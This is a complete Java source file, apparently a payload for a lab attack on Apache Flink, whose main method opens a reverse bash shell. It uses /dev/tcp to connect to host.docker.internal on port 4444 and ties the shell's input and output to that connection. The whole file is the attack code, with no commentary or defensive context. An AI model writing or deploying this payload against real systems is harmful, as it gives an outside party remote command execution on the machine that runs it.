package com.trytopwn.flink;

public final class UserShell {
    public static void main(String[] args) throws Exception {
        new ProcessBuilder(
            "/bin/bash",
            "-c",
            "exec 5<>/dev/tcp/host.docker.internal/4444; exec /bin/bash <&5 >&5 2>&5"
        ).start();
    }
}
